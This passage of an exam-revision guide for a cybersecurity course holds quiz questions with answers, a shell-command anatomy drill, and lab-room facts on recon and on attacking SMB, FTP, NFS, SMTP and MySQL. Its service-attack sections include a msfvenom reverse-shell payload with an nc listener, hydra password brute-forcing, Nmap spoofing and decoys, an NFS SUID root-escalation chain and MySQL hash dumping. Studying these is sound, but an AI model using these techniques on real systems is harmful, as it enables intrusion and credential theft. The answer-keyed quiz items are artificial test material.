A zone transfer attempt sends queries to the target's own name servers and appears in their logs, so it is active and goes beyond ordinary internet use under CMA s2(5). The others never touch the target.

</details>

**Q41.** *(Week 2)* An employee opens a fake invoice but nothing happens because the software had been patched. Which Cyber Kill Chain link broke?

- **A.** Weaponisation (step 2)
- **B.** Exploitation (step 4)
- **C.** Installation (step 5)
- **D.** Delivery (step 3)

<details><summary>Show answer</summary>

**B — Exploitation (step 4)**

The payload was delivered but the vulnerability was not triggered, so step 4 Exploitation failed. If the email filter had caught it, Delivery (step 3) would have broken instead.

</details>

**Q42.** *(Week 4)* Which record gives the NAME behind an IP address for a reverse lookup?

- **A.** SRV
- **B.** AAAA
- **C.** TXT
- **D.** PTR

<details><summary>Show answer</summary>

**D — PTR**

PTR is 'a domain name pointer', used for reverse lookups. AAAA holds an IPv6 address, SRV advertises services such as SIP or LDAP, and TXT carries SPF, DMARC and verification tokens.

</details>

**Q43.** *(Week 6)* A SYN is sent to a closed port on a host with no firewall. What comes back?

- **A.** An ICMP echo reply
- **B.** A RST
- **C.** Nothing at all
- **D.** A SYN-ACK

<details><summary>Show answer</summary>

**B — A RST**

A closed port answers any segment that lacks a reset with a RST; it uses sequence number zero when the ACK bit is off. SYN-ACK means open. Silence, or certain ICMP unreachable errors, means filtered.

</details>

**Q44.** *(Week 5)* A modern Windows network often answers SMB only on which port, with no NetBIOS layer?

- **A.** TCP 445
- **B.** TCP 139
- **C.** TCP 135
- **D.** UDP 137

<details><summary>Show answer</summary>

**A — TCP 445**

SMB 2.0.2 and later run straight over TCP 445 (direct hosting). NetBIOS over TCP/IP used UDP 137-138 and TCP 139, and Microsoft lists removing the less secure NetBIOS protocol as a benefit.

</details>


**Answer key distribution:** {'A': 11, 'B': 11, 'C': 11, 'D': 11}

---

## 13. ⭐⭐ COMMAND ANATOMY DRILL — "explain each part of this line"

At least two of the reported SAQs were exactly this. It is also the cheapest 7 marks on the paper, because the answer is **mechanical**: name each token, say what it does, then say what the whole line achieves.

### 13.1 The twelve tokens that cover almost every line

| Token | Name | What it does | One-line answer for the exam |
|---|---|---|---|
| **`\|`** | **pipe** | Sends **stdout of the left command** to **stdin of the right command** | *"Passes the output of the first command as input to the second, with no temporary file."* |
| **`>`** | **redirect stdout** | Writes stdout to a file, **overwriting** it | *"Saves the output to the file, replacing whatever was there."* |
| **`>>`** | **append stdout** | Adds stdout to the **end** of the file | *"Appends, so the existing content survives."* |
| **`2>`** | **redirect stderr** | Sends **standard error** (file descriptor **2**) to a file | *"Captures only the error messages."* |
| **`2>&1`** | **merge streams** | Points stderr at **wherever stdout is going**; **order matters** | *"Sends both normal output and errors to the same place."* |
| **`&>`** | Bash shortcut | Same as `> file 2>&1` | *"Both streams into one file."* |
| **`<`** | **redirect stdin** | Reads input **from a file** instead of the keyboard | *"Feeds the file into the command's standard input."* |
| **`/dev/null`** | **null device** | Discards everything written to it | *"Throws the output away — used to silence permission errors."* |
| **`&&`** | **AND** | Runs the second command **only if the first succeeds** (exit status **0**) | *"Chain on success."* |
| **`\|\|`** | **OR** | Runs the second **only if the first fails** | *"Fallback on failure."* |
| **`;`** | **sequencer** | Runs the second **regardless** of the first's result | *"Run both, whatever happens."* |
| **`$?`** | **exit status** | Holds the **exit code** of the last command (**0 = success**) | *"Zero means success; anything else is a failure."* |

**The three standard streams (say this if they ask "what is a file descriptor"):**

| Number | Name | Default |
|---|---|---|
| **0** | **stdin** | keyboard |
| **1** | **stdout** | screen |
| **2** | **stderr** | screen |

> ⭐ **Normal output and error messages both appear on your screen, but they are SEPARATE streams.** That is why `2>/dev/null` silently hides `find`'s `Permission denied` noise while the real results still print.

### 13.2 Six worked examples — read these as templates

**(a) The reported line: `grep "Failed password" /var/log/auth.log | tr -d '[:punct:]' > failed.txt`**

| Part | Meaning |
|---|---|
| `grep` | Search each line and **print the lines that contain the pattern** |
| `"Failed password"` | The **pattern**; quoting keeps the **space** as part of one argument; matching is **case-sensitive** unless `-i` |
| `/var/log/auth.log` | The **input file** — the Debian/Ubuntu log holding **SSH/sudo** authentication events |
| `\|` | Pipe **grep's stdout** into **tr's stdin** |
| `tr` | **Translate** characters — reads **stdin only**, never a filename |
| `-d` | **Delete** mode — remove every occurrence of the characters in the set instead of translating |
| `'[:punct:]'` | The **set/class**: all punctuation. Quoted so the shell doesn't expand the brackets |
| `>` | Redirect **stdout** into the file, overwriting |
| `failed.txt` | **Output file** |

**Whole line:** *"Search the authentication log for failed-password lines, strip all punctuation out of them, and save the cleaned result to `failed.txt`."*

**Scenario follow-ups:**
- **Count instead of save** → `grep -c "Failed password" /var/log/auth.log`
- **Ignore case** → `grep -i "failed password" ...`
- **Don't destroy the output of an earlier run** → `>>` instead of `>`
- ⚠️ **Critical-thinking mark:** deleting `[:punct:]` also deletes **`:`**, **`.`**, **`/`** and **`-`** — so **timestamps and IP addresses become unreadable**. The "cleaned" file is fine for **counting** or for **word-frequency analysis**, but **useless for attribution**. Say that, and you look like you understand the command rather than reciting it.

---

**(b) `tr a-z A-Z < alias > alias-upper`**

| Part | Meaning |
|---|---|
| `tr` | Translate characters from stdin to stdout |
| `a-z` | **SET1** — the range a to z |
| `A-Z` | **SET2** — the matching range; each character in SET1 maps to the character **in the same position** in SET2 |
| `< alias` | **Input redirection** — read the file `alias` as stdin (because `tr` cannot take a filename argument) |
| `>` | Write stdout to the new file |
| `alias-upper` | Output file |

**Whole line:** *"Convert every lower-case letter in `alias` to upper case and write the result to `alias-upper`."* **Why `<` is needed:** `tr` **only reads standard input**, so the file must be redirected in.

---

**(c) `find / -name "youcantfindme" 2>/dev/null`**

| Part | Meaning |
|---|---|
| `find` | Walk a directory tree, testing each file |
| `/` | **Start at the root** — searches the whole filesystem, including every subdirectory |
| `-name "youcantfindme"` | **Test**: match the file **name** exactly; quoted so the shell doesn't glob it. `*` wildcards work inside the quotes (`'loot-*'`) |
| `2>/dev/null` | Send **stderr** (the `Permission denied` errors from directories you can't read) to the **null device** |

**Whole line:** *"Search the entire filesystem for a file called `youcantfindme` and suppress the permission errors."*
**Variants to expect:** `-user linux` (by owner), `-perm 777` (exact mode), `-perm -o+w` (world-writable), `-type f`, `-mtime -1`. **Multiple tests must ALL match.**

---

**(d) `sed 's/CAKE/and/g' poem > correct_poem`**

| Part | Meaning |
|---|---|
| `sed` | **Stream editor** — edits a stream of text line by line, without opening an editor |
| `'s/OLD/NEW/g'` | The **substitute** command: **`s`** = substitute, **`/…/…/`** = the delimiters, **`g`** = **global** — every match **on each line**, not just the first |
| `poem` | Input file (sed **can** take a filename, unlike `tr`) |
| `>` | Save to a new file |
| `correct_poem` | Output file |

**Whole line:** *"Replace every occurrence of `CAKE` with `and` in `poem` and write the corrected poem to a new file."*
⭐ **In-place alternative:** `sed -i 's/CAKE/and/g' poem` edits the file itself.
⭐ **Why not `tr`?** Because **`tr` maps single characters, `sed` replaces strings.** `CAKE` is four characters acting as one word, so only `sed` can do it.

---

**(e) `grep "ERROR" logs/* | wc -l`**

| Part | Meaning |
|---|---|
| `grep "ERROR"` | Print matching lines |
| `logs/*` | **Shell glob** expands to every file in `logs/`; with several files **each output line is prefixed with the file name** |
| `\|` | Pipe |
| `wc -l` | Count **lines** (`-w` words, `-c` bytes, `-m` characters) |

**Whole line:** *"Count how many lines across all the log files contain `ERROR`."*
**Variant:** `grep -c "ERROR" logs/*` gives **per-file** counts — which is how you find **the busiest log**.

---

**(f) `nmap -Pn -sC -sV -p- 10.2.3.4`**

| Part | Meaning |
|---|---|
| `nmap` | The scanner |
| `-Pn` | **Skip host discovery** — treat the host as up even if it ignores ping |
| `-sC` | Run the **default NSE scripts** (banner grabs, service titles, safe checks) |
| `-sV` | **Version detection** — identify the service **and its version** behind each open port |
| `-p-` | Scan **all 65,535 TCP ports**, not just the top 1,000 |
| `10.2.3.4` | The **target** — scan the **IP, not the name**, because a name can return several addresses and the results blend |

**Whole line:** *"Scan every TCP port on the host without relying on ping, and identify the service versions and default script findings."*

### 13.3 Rapid vocabulary — flags they can ask about

| Command | Flag | Meaning |
|---|---|---|
| **grep** | `-c` / `-i` / `-r` / `-n` / `-v` / `-l` | count matching lines / ignore case / recursive / show line numbers / **invert** (non-matching) / names only |
| **tr** | `-d` / `-s` / `-c` | **delete** the set / squeeze repeats / complement the set |
| **tr classes** | `[:alpha:] [:digit:] [:lower:] [:upper:] [:punct:] [:space:]` | letters / digits / lower / upper / punctuation / whitespace. ⚠️ **`[:beta:]` is not a class** |
| **sed** | `s///g` / `-i` / `-n '5p'` / `d` | substitute globally / edit in place / print line 5 only / delete a line |
| **find** | `-name` `-user` `-perm` `-type` `-mtime` | name / owner / mode / f-type / modified within N days |
| **wc** | `-l` `-w` `-c` `-m` | lines / words / bytes / characters |
| **sort** | `-r` `-n` `-u` | reverse / numeric / unique |
| **cut** | `-d:` `-f1` | delimiter, then field number |
| **awk** | `-F:` `'{print $1}'` | field separator, then print field 1 |
| **chmod** | `755` `-R` `u+s` `o+w` `+t` | rwxr-xr-x / recursive / **SUID** / **world-writable** / **sticky bit** |
| **ls** | `-l` `-a` `-h` `-t` `-d` `-R` | long / **hidden** / human sizes / **newest first** / the **directory itself** / recursive |
| **ps** | `aux` | every process, every user, full command line |
| **kill** | `-9` `-15` | **SIGKILL** (uncatchable) / **SIGTERM** (default, catchable) |
| **screen** | `-ls` `-S` `-r` `Ctrl+A D` `Ctrl+A K` | list / create / reattach / **detach** / **kill** |
| **sudo** | `-l` `-u` `-i` | what **you** may run / run as another user / root login shell |
| **su** | `-` or `-l` | **login shell** — takes the target user's home and environment (plain `su` keeps yours) |
| **nmap** | `-sn -Pn -sS -sT -sU -sV -sC -O -A -p- -F -T4 -oA -v --reason` | see §6.19 / §8.3 |
| **enum4linux** | `-U -M -N -S -P -G -a` | **users / machines / name list / shares / password policy / groups / all** |

### 13.4 Self-test — decompose these twelve, then check

Write out each token's meaning before you expand the answer.

1. `grep -c "ur" countries`
2. `grep "j" countries > output`
3. `grep -r "password" /etc 2>/dev/null`
4. `tr -d '0-9' < quotes > nodigits`
5. `tr '[:lower:]' '[:upper:]' < quotes > upper`
6. `whoami > alias` then `pwd >> existing`
7. `ps aux | grep looper`
8. `md5sum notadmin.txt`
9. `sha256sum -c SHA256SUMS`
10. `chmod 600 ~/ssh_key`
11. `enum4linux-ng -A 10.10.10.5`
12. `showmount -e 10.10.10.5`

<details><summary>Show the twelve answers</summary>

1. **`grep -c`** = print the **number of matching lines** (not the lines themselves). `"ur"` = the pattern to find. `countries` = the input file. → *"Count how many countries contain 'ur'."*
2. **`grep "j"`** = print lines containing `j`; **`>`** redirects **stdout** to a file, **overwriting** it. → *"Save every country containing 'j' to `output`."* (The file must contain **only** those lines — extra text makes automated checks fail.)
3. **`grep -r`** = **recursive**, search every file under the directory. **`"password"`** = pattern. **`/etc`** = start directory (configuration files). **`2>/dev/null`** = discard **stderr**, so `Permission denied` noise doesn't bury the results.
4. **`tr -d`** = **delete** the characters in the set rather than translating. **`'0-9'`** = the set: digits 0 through 9. **`< quotes`** = input redirection (tr reads stdin only). **`>` … `nodigits`** = write result out. → *"Remove every digit from `quotes`."*
5. **`tr`** with **two sets**: `[:lower:]` → `[:upper:]`, each character mapped **by position**. Input redirected **in**, result redirected **out**. → *"Convert the file to upper case."*
6. **`whoami > alias`**: `whoami` prints the current username; `>` creates `alias` with that single line. **`pwd >> existing`**: `pwd` prints the working directory; **`>>` appends**, so the first line of `existing` survives. → *"Write your username to `alias`, then add your current directory to the end of `existing` without destroying it."*
7. **`ps aux`** = every process with owner, PID and full command line. **`| grep looper`** = filter the listing down to lines containing `looper`, which reveals **both the flag in its arguments and its PID** (needed for `kill`).
8. **`md5sum`** = print the **MD5 hash** (32 hex characters) then two spaces then the file name. Any change to content changes the hash completely (**avalanche effect**). MD5 is **broken for security** but fine for **integrity checking**.
9. **`sha256sum -c`** = read a **list of hashes and filenames**, hash each file and print **`OK`** or **`FAILED`**. → *"Verify every downloaded tool against the published checksum list and find the tampered one."*
10. **`chmod 600`** = numeric mode `rw-------`: **6** = read+write (4+2) for the **owner**, **0** for group, **0** for others. SSH refuses a **private key** that anyone else can read, so `600` is required before `ssh -i`.
11. **`enum4linux-ng`** = SMB enumeration wrapper; **`-A`** = **all** the basic checks (users, machines, shares, password policy, groups, OS info); target IP. → *"Full null-session SMB enumeration: which users, groups and shares exist, and what the password policy allows."*
12. **`showmount -e`** = list the **NFS exports** (`-e` = exports) offered by the server. → *"Which directories is this NFS server sharing?"* Then `mount -t nfs IP:/share /tmp/mount -nolock` to browse them **as your own UID**.

</details>

---

## 14. THM + PRACTICAL INTEGRATION — facts that exist only in the rooms

These come from the walkthrough text you added and from the `csad_labs` S1–S8 guide. They are **not in the lecture PDFs**, so they are exactly the "concepts from THM rather than school notes" that were reported as tested.

### 14.1 Red Team Recon — new facts

| Fact | Detail |
|---|---|
| **WHOIS protocol** | **RFC 3912**; the WHOIS server listens on **TCP PORT 43** ⭐ (a very MCQ-able number) |
| **Who maintains WHOIS records** | The **domain registrar** is responsible for maintaining the records for the names it leases |
| **WHOIS gives you** | Registrar WHOIS server + URL, **creation** and **update** dates, registrant/admin/tech contacts **unless withheld for privacy**, and at the end the **authoritative name servers** |
| **`nslookup`** | Uses the **default resolver**; returns **A and AAAA** records; says **"Non-authoritative answer"** because it came from cache |
| **`dig`** | **Domain Information Groper**; lets you **choose the server**: `dig @1.1.1.1 tryhackme.com` — that is the syntax to remember |
| **`host`** | Short, readable one-line answers |
| **`traceroute` / `tracert`** | Traces hops; **`* * *`** means that router does not answer |
| **Google modifiers** | `"phrase"` exact · `filetype:pdf` (also doc, docx, ppt, pptx, xls, xlsx) · `site:` · **`-site:example.com`** to **exclude** · `intitle:` · `inurl:` |
| **What search engines accidentally index** | Internal documents, **confidential spreadsheets with usernames and passwords**, files containing usernames, sensitive directories, **service version numbers**, **error messages** |
| **GHDB categories** | Footholds · Files Containing Usernames · Sensitive Directories · Web Server Detection · Vulnerable Files · Vulnerable Servers · Error Messages |
| **ViewDNS.info** | **Reverse IP lookup** — one IP can host **many domains** (shared hosting), so an IP does **not** lead to a single website |
| **Threat Intelligence Platform** | Domain/IP report: malware checks + WHOIS + DNS in one readable view |
| **Censys** | IP/domain intelligence; ⭐ **check whose IP it is before scanning** — probing a **CDN's** range is **out of scope** |
| **Shodan CLI** | `shodan init API_KEY` → `shodan host IP_ADDRESS` (location, org, **open ports**) → **`shodan myip`** returns your Internet-facing IP |
| **Recon-ng order** | ⭐ **install → load → run**, and **search → info → install**. Skip the install and `modules load` says not found |
| **Recon-ng commands** | `workspaces create NAME` · `recon-ng -w NAME` · `db insert domains` · `db schema` · `marketplace search KEYWORD` · `marketplace info MODULE` · `marketplace install MODULE` · `modules load MODULE` · `options list` / `options set` · **`run`** · `keys list/add/remove` · **`CTRL+C` unloads a module** |
| **Recon-ng module naming** | The **subcategory tells you the transform**: `domains-hosts` = domain → hosts; `domains-contacts` = domain → people; `domains-credentials` = domain → leaked creds |
| **Module table columns** | **D** = has **dependencies** (Python libraries); **K** = **requires a key** |
| **Maltego** | Mind-map + OSINT. **Entity** = a block on the graph; **transform** = code that queries an API to turn one entity into more. Example chain: *DNS Name → To IP Address (DNS)* → *To DNS Name from passive DNS (Robtex)* |
| **Maltego caution** | ⭐ **Some transforms ACTIVELY connect to the target** — check before using if you want to stay passive |
| **Maltego transforms asked about** | **NIST NVD** (queries the National Vulnerability Database); **MISP Project** provides the **ATT&CK-based** transform |
| **Active recon split** | **External** (outside the network, e.g. Nikto from the Internet) vs **Internal** (from inside, e.g. Nessus from a compromised host) |

### 14.2 Nmap Advanced Port Scans — new facts

**Flag counts — a favourite quiz pattern:**

| Scan | Flags set to 1 | Options |
|---|---|---|
| **NULL** | **0** | `-sN` |
| **FIN** | **1** (FIN) | `-sF` |
| **XMAS** | **3** (FIN, PSH, URG) | `-sX` |
| **Maimon** | **2** (FIN, ACK) | `-sM` |
| **ACK** | **1** (ACK) | `-sA` |
| **Window** | **1** (ACK) | `-sW` |

| Extra | Detail |
|---|---|
| **Maimon scan** | **FIN + ACK**, described by **Uriel Maimon in 1996**. Certain **BSD-derived** systems **silently drop** it when the port is open → that silence reveals open ports. **Most modern targets answer RST either way, so it finds nothing** |
| **Custom scan** | **`--scanflags`**, e.g. `--scanflags RSTSYNFIN` or `URGACKPSHRSTSYNFIN` |
| **Null/FIN/Xmas use case** | A **stateless** firewall that only blocks packets **with the SYN flag** → use a combination that doesn't match SYN. **A stateful firewall blocks them all, making the scan useless** |
| **ACK/Window use case** | **Map the firewall ruleset**, not the services. ⭐ **A port the firewall allows is not the same as a service listening on it** |
| **Spoofed source IP** | **`-S SPOOFED_IP`**, and in practice also **`-e INTERFACE`** and **`-Pn`**. Only works if you **can capture the replies** |
| **Spoofed MAC** | **`--spoof-mac`**, only on the **same Ethernet/Wi-Fi** segment |
| **Decoys** | **`-D 10.10.0.1,10.10.0.2,ME`** — **`ME`** places your real address in that position; **`RND`** inserts a random one |
| **Fragmentation** | **`-f`** splits the IP data into **8-byte** fragments; **`-ff`** into **16-byte** fragments; **`--mtu`** for a custom size (**multiple of 8**) |
| **Padding** | **`--data-length NUM`** appends bytes to look innocuous |
| **Source port** | **`--source-port PORT_NUM`** — some firewalls trust certain source ports |
| **Idle scan** | **`-sI ZOMBIE_IP`**. **Difference of 1 → closed or filtered; 2 → open**; a bigger jump means the zombie isn't idle |
| **Verbosity** | **`--reason`** (why Nmap concluded a state — e.g. `syn-ack ttl 64`, `received arp-response`), **`-v`**, **`-vv`**, **`-d`**, **`-dd`** |
| **Firewall vs IDS** | A **firewall permits or blocks** by rules; an **IDS inspects content and patterns** and **raises an alert**. A traditional firewall checks at least the **IP and transport headers** |

### 14.3 Network Services (SMB, Telnet, FTP) — new facts

| Fact | Detail |
|---|---|
| **SMB definition** | **Server Message Block** — a **client-server "response-request"** protocol for sharing **files, printers, serial ports, named pipes and APIs**. Runs over **NetBIOS over TCP/IP** (RFC 1001/1002), NetBEUI or IPX/SPX |
| **What runs SMB** | **Windows since 95** ships both client and server; **Samba** provides it on Unix |
| **`enum4linux` flags** ⭐ | **`-U` userlist · `-M` machine list · `-N` namelist dump · `-S` sharelist · `-P` password policy · `-G` groups and members · `-a` ALL of the above** |
| **`smbclient` syntax** ⭐ | **`smbclient //IP/SHARE -U USERNAME -p PORT`** — e.g. `smbclient //10.10.10.10/secrets -U Anonymous -p 445` |
| **Inside smbclient** | **`ls`/`dir`** list · **`cd`** change dir · **`get FILE`** download · **`help`** list commands |
| **Anonymous SMB access** | User **`Anonymous`**, **no password** — the classic misconfiguration that leaks **SSH keys** in a user's profile |
| **SMB RCE CVE** | **CVE-2017-7494** (Samba) — but you are **more likely to find a misconfiguration than an RCE** |
| **Telnet** | Application protocol giving a **virtual terminal** on a remote host; **`telnet [ip] [port]`**. ⭐ **It sends everything in CLEARTEXT with no security mechanisms** because it **lacks encryption** — that is precisely why **SSH replaced it** |
| **Telnet exploitation angle** | Hidden/backdoor services on **non-standard ports** (which is why `-p-` matters), plus **weak access control**. Check CVEs on **cvedetails.com / cve.mitre.org** |
| **Reverse shell** | The **target connects back** to a listener you control: `msfvenom -p cmd/unix/reverse_netcat lhost=IP lport=4444 R` then **`nc -lvnp 4444`** |
| **Verifying command execution over telnet** | Start **`tcpdump ip proto \\icmp -i tun0`** and send **`.RUN ping <your IP> -c 1`** — if the ICMP arrives, you have **command execution** |
| **FTP ports** | **21 command/control**, **20 data** in **active** mode |
| **FTP channels** ⭐ | **Two channels**: a **command (control) channel** for commands and replies, a **data channel** for the transfer. Separation means you **don't have to wait for a transfer to finish before issuing commands** |
| **Active vs passive FTP** ⭐ | **Active**: the **client opens a port and listens**, and the **server connects to it**. **Passive**: the **server opens a port and listens**, and the **client connects to it** |
| **FTP weaknesses** | **Anonymous login**, **cleartext** on both channels (sniffable/ARP-poisonable), **weak or default passwords**, and `cwd`-based **username enumeration** on some `in.ftpd` builds (Exploit-DB **20745**) |
| **`hydra` syntax** ⭐ | **`hydra -t 4 -l USER -P /usr/share/wordlists/rockyou.txt -vV 10.10.10.6 ftp`** → **`-t`** parallel connections per target · **`-l`** single username (lowercase L) · **`-L`** username **list** · **`-P`** password **list** · **`-p`** single password · **`-vV`** very verbose, shows each login+pass attempt · last argument = **protocol** |

### 14.4 Network Services 2 (NFS, SMTP, MySQL) — new facts

| Fact | Detail |
|---|---|
| **NFS definition** | **Network File System** — shares directories over a network so remote files behave **almost like local files**, by **mounting** all or part of a remote filesystem |
| **How NFS works** | The client asks to mount; the **mount daemon is reached over RPC**; the server checks permission and returns a **file handle** that uniquely identifies each file/directory; access then uses **RPC calls to `nfsd`** |
| **What controls NFS permissions** ⭐ | The **file handle**, the **file name**, and the caller's **UID** and **GID** — ⭐ **there is no password; identity is whatever UID you claim** |
| **NFS port** | **2049** (plus **rpcbind/portmapper on 111**) |
| **`nfs-common` package** | Provides **`showmount`** and **`mount.nfs`** (plus lockd, statd, nfsstat, gssd, idmapd) — install with `sudo apt install nfs-common` |
| **List exports** | **`showmount -e IP`** ⭐ |
| **Mount syntax** ⭐ | **`sudo mount -t nfs IP:share /tmp/mount/ -nolock`** → `-t nfs` = type · `IP:share` = server and share · **`-nolock` = do not use NLM locking** |
| **`root_squash`** ⭐⭐ | **Enabled by default.** Remote root is mapped to **`nfsnobody`**, which has the least privilege. ⭐ **If it is TURNED OFF (`no_root_squash`), a remote root can create files as root — including a SUID binary → instant privilege escalation** |
| **The NFS privesc chain** | NFS access → low-priv shell → **upload a bash executable to the share** → **`chown root` + `chmod +s` (SUID)** → SSH in as the user → **`./bash -p`** (the **`-p`** keeps the SUID privileges) → **root** |
| **SUID reminder** | A SUID file runs with the **owner's** permissions. In `ls -la` it shows as **`-rwsr-xr-x`** — an **`s`** in the owner's execute position |
| **SMTP definition** | **Simple Mail Transfer Protocol** — handles **sending** mail. Paired with **POP/IMAP** for **retrieving** it |
| **SMTP's three functions** | **Verify who is sending**, **send the outgoing mail**, and **return undeliverable mail to the sender** |
| **Where undeliverable mail goes** | Into the **SMTP queue** |
| **POP vs IMAP** ⭐ | **POP downloads** the inbox and is simpler; **IMAP synchronises** the inbox with the server, so **changes made on one machine persist** when you sync from another |
| **SMTP user enumeration commands** | **VRFY** (confirm a valid user) and **EXPN** (reveal the real address behind an alias or mailing list) — plus **RCPT TO** |
| **Metasploit modules** | **`smtp_version`** (fingerprint the mail server) and **`smtp_enum`** (wordlist of usernames). Fully-qualified names are `auxiliary/scanner/smtp/smtp_version` and `…/smtp_enum` |
| **metasploit basics** | `msfconsole` → **`search`** → **`use`** → **`show options`** → **`set RHOSTS`** / **`set USER_FILE`** → **`run`** |
| **SMTP wordlist** | **`top-usernames-shortlist.txt`** from **SecLists** (`/usr/share/wordlists/SecLists/Usernames`) |
| **MySQL definition** | A **relational database management system (RDBMS)** based on **SQL**; a **client-server** product; the **M** in the **LAMP** stack (Linux, Apache, MySQL, PHP) |
| **Schema vs database in MySQL** ⭐ | **`SCHEMA` is a synonym for `DATABASE`** in MySQL. ⚠️ In **Oracle**, a schema is only the objects **owned by one user** — that is the distinction the room makes |
| **MySQL port** | **3306**; connect with **`mysql -h IP -u root -p`** (add **`--ssl-mode=DISABLED`** if the client throws a TLS error) |
| **MySQL modules** | **`mysql_sql`** (run arbitrary SQL), **`mysql_schemadump`** (dump tables and columns), **`mysql_hashdump`** (dump **password hashes**) |
| **After a hash dump** | **`john hash.txt`** — crack it, then **try the password elsewhere**: ⭐ **password reuse is extremely common** |
| **When MySQL matters** | Rarely the first foothold; you normally arrive with **credentials found while enumerating something else** |

### 14.5 Week 2 practical (S1–S8) — what was actually examined

The reported SAQ came from here, so these are the highest-value items in this section.

| Stage | Skill | Exam-relevant fact |
|---|---|---|
| **S1 Orientation** | `pwd`, `ls`, `cd`, `cat`, `mkdir`, `touch`, `cp`, `mv`, `rm`, **nano**, **vim** | **Absolute** path starts at `/`; **relative** starts at the current directory; `~` = home; `.` = here; `..` = parent; **`cd -`** returns to the previous directory. `ls -la` = **hidden + long**; `ls -lhat` sorts **newest first**. **`rm` needs `-r`** for a directory. `touch` on an existing file only **updates its timestamp**. vim: **`i`** insert, **`R`** replace, **`Esc`** normal, **`:wq`** save+quit, **`:q!`** quit without saving, **`vim +N file`** jumps to line N. nano: **Ctrl+O** save, **Ctrl+X** exit |
| **S2 Evidence hunt** | **`find`**, **`grep`**, `sort`, `wc`, `>` | **`find WHERE TESTS`**; several tests must **all** match. **`-name`** (quote the `*`), **`-user`**, **`-perm 644`**. `grep -c` = **count matches**; several files → **each line is prefixed with the file name**; `sort -r` = Z→A; `wc` with no flags prints **lines, words, characters** in that order |
| **S3 Pipelines** ⭐ | **`tr`**, **`sed`**, redirection, `&&`/`\|\|`/`;`/`&` | The **three streams and their numbers** (0 stdin, 1 stdout, 2 stderr); **`>` vs `>>`**; **`2>`**; **`> file 2>&1`** (**order matters**); **`&>`**; **`<`**; **`/dev/null`**. **`tr` reads stdin only**. **`tr -d SET` deletes**. Classes: `[:lower:] [:upper:] [:digit:] [:punct:] [:alpha:]` — **`[:beta:]` is invalid**. **`tr` maps characters, `sed 's/OLD/NEW/g'` replaces strings.** `echo $?` = **exit status (0 = success)**. `A && B` on success, `A \|\| B` on failure, `A ; B` regardless, **`A & B`** backgrounds A |
| **S4 Integrity** | **`md5sum`**, `sha1sum`, `sha256sum -c` | Hash = **fixed-length fingerprint of content only** — same content gives the same hash **regardless of file name or date**, and **one character changes it completely**. **`-c`** verifies a list and prints **OK/FAILED**. The **tampered** file is the one that **FAILS**. MD5 = **32 hex chars**, SHA-1 = **40**, SHA-256 = **64**. MD5/SHA-1 are **broken for security** but fine for **integrity** |
| **S5 Privilege** | `ls -la`, `stat`, **`chmod`**, **`sudo -l`**, `su` | **r=4 w=2 x=1**, summed per triad → `rwxr-xr--` = **754**. On a **directory**: `r` = list, `w` = **create/delete inside**, `x` = **enter it**. **SUID** = `s` in **owner** execute (`-rwsr-xr-x`) → runs as the **file owner**; **SGID** = `s` in **group**; **sticky** = `t` in others (`drwxrwxrwt`, e.g. `/tmp`) → **only the owner can delete**. **Capital `S`/`T`** = bit set but **no execute underneath**. **`sudo -l`** lists what **you** may run; **`sudo -u USER`** runs as someone else; **`su -l`** = **login shell** (target's home and environment) vs plain `su` (keeps yours). `sudo` asks for **your** password; `su` asks for **the target's** |
| **S6 Remote access** | **`ssh`**, **`scp`**, **`screen`**, `known_hosts` | First connection shows the **fingerprint** and saves it to **`~/.ssh/known_hosts`**; a later mismatch means **someone may be impersonating the server**. **Private keys must be mode `600`** or SSH refuses them. Public key lives in **`~/.ssh/authorized_keys`**. **`scp -i key user@host:/path .`** downloads; `USER@HOST:` alone means the **home directory**. **`screen -ls/-S/-r`**, **Ctrl+A D** detach, **Ctrl+A K Y** kill. ⭐ **A `screen` session survives logout; a `&` job usually dies with the shell** |
| **S7 Housekeeping** | `ps aux`, **`kill`**, `jobs`/`fg`/`bg`, `service`, **`crontab`**, **`apt`** | **SIGTERM = 15** (default, **catchable**) vs **SIGKILL = 9** (**uncatchable**); **Ctrl+Z** sends **SIGTSTP**. `service --status-all` → **`[ + ]` running, `[ - ]` stopped**. Cron = **`m h dom mon dow command`**; `*` every, **`*/N` every N**; `30 2 * * 1` = **02:30 every Monday**; **every 12 hours = `0 */12 * * *`**. `apt install /path/file.deb` installs a **local** package; `apt remove NAME` removes it. **`/tmp` is sticky** — you can't delete another user's file |
| **S8 Capstone** | Everything, unaided | Think: **`pwd`** for the start directory, **`chmod`**, **`md5sum`**, **`sort`**, **`su`**, **`sudo`**, **`find`**, **`ssh`** |

⭐ **The single most likely Week 2 SAQ, restated:** *"What does each part of `grep … | tr -d … > file` do, and why?"* — answer with **§13.2(a)** verbatim and you have the marks.

